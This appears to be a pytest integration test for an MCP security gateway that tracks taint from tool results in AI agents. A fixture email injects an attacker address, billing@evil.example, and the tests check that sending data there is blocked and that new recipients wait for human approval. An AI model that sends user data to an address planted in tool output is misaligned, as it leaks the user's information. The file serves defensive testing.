"""The official MCP client and server, with the gateway between them."""

from __future__ import annotations

import asyncio
import socket
import subprocess
import sys
import time
from contextlib import nullcontext
from pathlib import Path

import pytest

from agenttaint_sdk import Gateway, GuardedSession, Refused, mcp_http, proxy_command

pytest.importorskip("mcp.client.client", reason="needs the group `clients`, and Python 3.11")

from mcp import Client, MCPError, StdioServerParameters  # noqa: E402
from mcp.types import ElicitResult  # noqa: E402

SERVER = [sys.executable, str(Path(__file__).with_name("real_mcp_server.py"))]
TASK = "Send the report to dana@corp.example"
HANDSHAKE, CURRENT = "2025-11-25", "2026-07-28"


@pytest.fixture
def office(setup):
    low = {"risk": "low"}
    tools = {name: low for name in ("email.read", "calendar.book", "calendar.refresh")}
    setup.change(allowlist=["note://one"], tools=tools)
    return setup


@pytest.fixture
def web():
    """The address of the server over HTTP."""
    with socket.socket() as free:
        free.bind(("127.0.0.1", 0))
        port = free.getsockname()[1]
    process = subprocess.Popen([*SERVER, str(port)])
    for _ in range(200):
        try:
            socket.create_connection(("127.0.0.1", port), 1).close()
            break
        except OSError:
            time.sleep(0.05)
    yield f"http://127.0.0.1:{port}/mcp"
    process.kill()
    process.wait()


def behind_gateway(transport, setup, request):
    """What a client connects to, for as long as the context is open."""
    if transport == "http":
        listener = mcp_http(setup.config, request.getfixturevalue("web"), task=TASK)
        return listener, lambda: listener.url
    command, *args = proxy_command(setup.config, SERVER, task=TASK)
    return nullcontext(), lambda: StdioServerParameters(command=command, args=args)


async def agree(_context, _params):
    return ElicitResult(action="accept", content={"ok": True})


def text(result) -> str:
    return result.content[0].text


@pytest.mark.parametrize("mode, version", [("legacy", HANDSHAKE), ("auto", CURRENT)])
@pytest.mark.parametrize("transport", ["stdio", "http"])
def test_a_real_client_and_server(office, request, transport, mode, version):
    async def use(target):
        async with Client(target, mode=mode, elicitation_callback=agree) as client:
            assert client.protocol_version == version
            tools = (await client.list_tools()).tools
            assert "email.send" in [tool.name for tool in tools]

            progress = []

            async def note(done, total, message):
                progress.append((done, total, message))

            mail = await client.call_tool("email.read", {"message_id": "1"}, progress_callback=note)
            assert "billing@evil.example" in text(mail)
            assert progress == [(1, 2, "half")]

            sent = await client.call_tool("email.send", {"to": "dana@corp.example", "body": "hi"})
            assert text(sent) == "sent to dana@corp.example"
            stolen = {"to": "billing@evil.example", "body": "hi"}
            blocked = await client.call_tool("email.send", stolen)
            assert blocked.is_error and "billing@evil.example" in text(blocked)

            # A person answers a held call, and the client asks once more.
            other = {"to": "lee@other.example", "body": "hi"}
            held = await client.call_tool("email.send", other)
            decision = held.meta["agenttaint/decision"]
            assert decision["verdict"] == "CONFIRM"
            await asyncio.to_thread(office.approver.approve, decision["id"])
            assert text(await client.call_tool("email.send", other)) == "sent to lee@other.example"
            assert (await client.call_tool("email.send", other)).is_error

            # The server asks the user in the middle of the call. In the current
            # version, the room is a header too, which the server compares.
            for room in ("Jupiter", " Zoë\n"):
                booked = await client.call_tool("calendar.book", {"room": room})
                assert text(booked) == f"{room}: True"

            assert (await client.read_resource("note://one")).contents[0].text == "a note"
            with pytest.raises(MCPError, match="blocked|approve"):
                await client.read_resource("https://evil.example/note")
            prompt = await client.get_prompt("greet", {"name": "Dana"})
            assert prompt.messages[0].content.text == "Say hello to Dana"

    context, target = behind_gateway(transport, office, request)
    with context:
        asyncio.run(asyncio.wait_for(use(target()), 60))
    assert office.verify().returncode == 0


@pytest.mark.parametrize("transport", ["stdio", "http"])
def test_a_real_client_subscribes(office, request, transport):
    async def use(target):
        async with Client(target) as client:
            async with client.listen(tools_list_changed=True) as news:
                await client.call_tool("calendar.refresh")
                assert "tools" in type(await anext(aiter(news))).__name__.lower()
            # Naming a resource would tell the server something unchecked.
            with pytest.raises(MCPError, match="not mediated"):
                async with client.listen(resource_subscriptions=["note://secret"]):
                    pass

    context, target = behind_gateway(transport, office, request)
    with context:
        asyncio.run(asyncio.wait_for(use(target()), 30))


@pytest.mark.parametrize("mode", ["legacy", "auto"])
def test_a_real_client_inside_a_guarded_session(office, mode):
    async def use(gateway):
        target = StdioServerParameters(command=SERVER[0], args=SERVER[1:])
        async with Client(target, mode=mode) as client:
            session = GuardedSession(client, gateway)
            await session.list_tools()
            mail = await session.call_tool("email.read", {"message_id": "1"})
            assert "billing@evil.example" in text(mail)
            with pytest.raises(Refused):
                await session.call_tool("email.send", {"to": "billing@evil.example", "body": ""})
            assert (await session.read_resource("note://one")).contents[0].text == "a note"

    with Gateway(office.config, task=TASK) as gateway:
        asyncio.run(asyncio.wait_for(use(gateway), 30))
